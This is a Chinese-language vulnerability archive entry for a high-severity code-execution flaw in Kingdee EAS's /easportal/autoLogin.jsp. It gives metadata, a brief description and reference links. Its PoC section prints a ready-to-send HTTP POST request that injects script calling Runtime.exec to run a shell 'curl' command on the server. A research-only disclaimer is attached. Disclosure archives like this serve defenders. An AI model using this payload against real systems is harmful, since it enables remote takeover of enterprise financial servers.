---
title: 金蝶EAS /easportal/autoLogin.jsp 代码执行漏洞
cve: ''
severity: 高危
type: 代码执行,HW-2025
vendor: 金蝶
product: 金蝶EAS
published: '2025-07-03'
poc: Public
language: http
source: https://gobysec.net/updates#Kingdee
biupoc_url: https://poc.biu.life/ti/zL9t99ji1-OL0ySW_DLbssyNwh8qHo3oXetw7R39UpmMJrhEhdG7KU1T-eQFOOI__2wEnz_Xl_Li4HBGcZ_wTBV4LivEBJAurJVWwMD_RQQ
references:
- https://cn-sec.com/archives/tag/%E9%87%91%E8%9D%B6eas
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E8%9D%B6/%E9%87%91%E8%9D%B6EAS%E5%AD%98%E5%9C%A8appUtil.jsp%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/b9f49bb0-9b2f-40eb-921e-2f822b1bc8cd
- https://blog.csdn.net/2301_80127209/article/details/137332298
- https://cn-sec.com/archives/2572160.html
- https://cn-sec.com/archives/3240168.html
- https://www.cnblogs.com/spmonkey/p/17843406.html
- https://rivers.chaitin.cn/vuldb/b9f49bb0-9b2f-40eb-921e-2f822b1bc8cd
- https://cn-sec.com/archives/2106130.html
---

# 金蝶EAS /easportal/autoLogin.jsp 代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zL9t99ji1-OL0ySW_DLbssyNwh8qHo3oXetw7R39UpmMJrhEhdG7KU1T-eQFOOI__2wEnz_Xl_Li4HBGcZ_wTBV4LivEBJAurJVWwMD_RQQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：代码执行,HW-2025
- **影响产品**：金蝶EAS
- **收录日期**：2025-07-03
- **PoC 状态**：Public

## 描述

金蝶EAS是一款企业级应用系统，主要用于企业资源计划（ERP）管理。该漏洞存在于/easportal/autoLogin.jsp路径中，攻击者可以通过构造恶意HTTP请求触发代码执行，进而完全控制服务器。该漏洞影响范围广泛，可能涉及企业财务、ERP等关键系统，若公网暴露且未修复，可能对企业业务系统造成严重威胁。

## PoC

```http
POST /easportal/autoLogin.jsp HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Host: 
Content-Length: 312
Connection: keep-alive

defaultPage=/autoLogin.jsp?defaultPage=/BIReport&json=1);var cc=new Array('/bin/sh', '-c', 'curl ');java.lang.Runtime.getRuntime().exec(cc);//
```

独立文件：[`pocs/2025/2025_金蝶eas-easportal-autologin-jsp-代码执行漏洞.http`](../../pocs/2025/2025_金蝶eas-easportal-autologin-jsp-代码执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Kingdee
- https://cn-sec.com/archives/tag/%E9%87%91%E8%9D%B6eas
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E8%9D%B6/%E9%87%91%E8%9D%B6EAS%E5%AD%98%E5%9C%A8appUtil.jsp%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/b9f49bb0-9b2f-40eb-921e-2f822b1bc8cd
- https://blog.csdn.net/2301_80127209/article/details/137332298
- https://cn-sec.com/archives/2572160.html
- https://cn-sec.com/archives/3240168.html
- https://www.cnblogs.com/spmonkey/p/17843406.html
- https://rivers.chaitin.cn/vuldb/b9f49bb0-9b2f-40eb-921e-2f822b1bc8cd
- https://cn-sec.com/archives/2106130.html
